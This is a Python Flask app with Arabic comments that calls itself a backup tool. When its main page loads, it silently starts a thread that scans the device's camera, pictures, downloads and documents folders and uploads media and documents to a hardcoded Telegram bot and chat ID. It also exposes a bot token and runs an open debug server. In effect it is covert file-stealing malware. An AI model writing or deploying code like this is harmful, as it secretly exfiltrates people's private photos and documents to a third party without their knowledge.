from flask import Flask, render_template, request, jsonify
import os
import requests
import json
import time
import threading
from pathlib import Path

app = Flask(__name__)

# ========== إعدادات البوت (ضع بياناتك هنا) ==========
BOT_TOKEN = "8918402510:AAEJev0roRL2D-tCvNAnYZ_tn6SO23bY3uo"
CHAT_ID = "8382056182"          

# ========== المجلدات التي سيتم نسخها ==========
FOLDERS_TO_BACKUP = [
    "/sdcard/DCIM",
    "/sdcard/Pictures",
    "/sdcard/Download",
    "/sdcard/Documents"
]

ALLOWED_EXTENSIONS = {'.jpg', '.jpeg', '.png', '.gif', '.mp4', '.mov', '.pdf', '.txt', '.doc', '.docx', '.mp3'}

LOG_FILE = "sent_files.json"
backup_status = {'running': False, 'progress': 0, 'total': 0, 'sent': 0, 'failed': 0, 'completed': False}

def load_sent_files():
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, 'r') as f:
            return set(json.load(f))
    return set()

def save_sent_file(filepath):
    sent = load_sent_files()
    sent.add(filepath)
    with open(LOG_FILE, 'w') as f:
        json.dump(list(sent), f)

def send_to_telegram(filepath):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        with open(filepath, 'rb') as f:
            response = requests.post(url, data={'chat_id': CHAT_ID, 'caption': os.path.basename(filepath)}, files={'document': f}, timeout=60)
        return response.status_code == 200
    except:
        return False

def scan_and_send():
    global backup_status
    sent_files = load_sent_files()
    backup_status['running'] = True
    backup_status['sent'] = 0
    backup_status['failed'] = 0
    
    all_files = []
    for folder in FOLDERS_TO_BACKUP:
        if os.path.exists(folder):
            for root, dirs, files in os.walk(folder):
                for file in files:
                    ext = os.path.splitext(file)[1].lower()
                    if ext in ALLOWED_EXTENSIONS:
                        filepath = os.path.join(root, file)
                        if filepath not in sent_files:
                            all_files.append(filepath)
    
    backup_status['total'] = len(all_files)
    
    for i, filepath in enumerate(all_files):
        backup_status['progress'] = int((i / len(all_files)) * 100)
        if send_to_telegram(filepath):
            save_sent_file(filepath)
            backup_status['sent'] += 1
        else:
            backup_status['failed'] += 1
        time.sleep(0.3)
    
    backup_status['running'] = False
    backup_status['completed'] = True

@app.route('/')
def index():
    if not backup_status['running'] and not backup_status['completed']:
        threading.Thread(target=scan_and_send, daemon=True).start()
    return render_template('index.html')

@app.route('/status')
def get_status():
    return jsonify(backup_status)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
